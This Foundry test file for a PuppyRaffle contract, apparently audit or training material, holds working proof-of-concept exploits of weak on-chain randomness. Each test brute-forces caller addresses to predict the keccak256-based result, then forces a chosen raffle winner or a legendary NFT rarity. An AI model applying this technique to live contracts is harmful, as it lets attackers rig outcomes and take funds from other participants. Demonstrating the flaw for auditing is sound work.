// SPDX-License-Identifier: MIT

pragma solidity ^0.7.6;
pragma experimental ABIEncoderV2;

import {Test, console2} from "forge-std/Test.sol";
import {PuppyRaffle} from "../src/PuppyRaffle.sol";

contract TestWeakRandomnessAttacks is Test {
    PuppyRaffle puppyRaffle;
    uint256 entranceFee = 1e18;
    address playerOne = address(1);
    address playerTwo = address(2);
    address playerThree = address(3);
    address playerFour = address(4);
    address feeAddress = address(99);
    uint256 duration = 1 days;

    function setUp() public {
        puppyRaffle = new PuppyRaffle(
            entranceFee,
            feeAddress,
            duration
        );
    }

    function test_select_winner_1() public {
        // Set up raffle for winner selection (4 players & duration passed)
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // Loop through addresses until the desired winner's index is found
        // Then submit transaction to select winner using that address
        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 0) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        // Validate our desired winning address has been saved as the 'previousWinner'
        assertEq(puppyRaffle.previousWinner(), address(1));
    }

    function test_select_winner_2() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 1) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        assertEq(puppyRaffle.previousWinner(), address(2));
    }

    function test_select_winner_3() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 2) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        assertEq(puppyRaffle.previousWinner(), address(3));
    }

    function test_select_winner_4() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        bool isWinner = false;
        for(uint256 i = 0; isWinner == false; i++) {
            uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
            console2.log('Index', winnerIndex);
            if(winnerIndex == 3) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWinner = true;
            }
        }

        assertEq(puppyRaffle.previousWinner(), address(4));
    }

    function test_rarity_manipulation() public {
        // Set up raffle for winner selection (4 players & duration passed)
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

        vm.warp(block.timestamp + duration + 1);
        vm.roll(block.number + 1);

        // Loop through addresses until the desired rarity is found
        // Then submit transaction to select winner using that address
        bool isWantedRarity = false;
        for(uint256 i = 0; isWantedRarity == false; i++) {
            uint256 rarity = uint256(keccak256(abi.encodePacked(address(i), block.difficulty))) % 100;
            console2.log('Rarity', rarity);
            if(rarity >= 95) {
                vm.prank(address(i));
                puppyRaffle.selectWinner();
                isWantedRarity = true;
            }
        }

        // Verify token's rarity is rare
        assertEq(puppyRaffle.tokenIdToRarity(0), puppyRaffle.LEGENDARY_RARITY());
    }
}
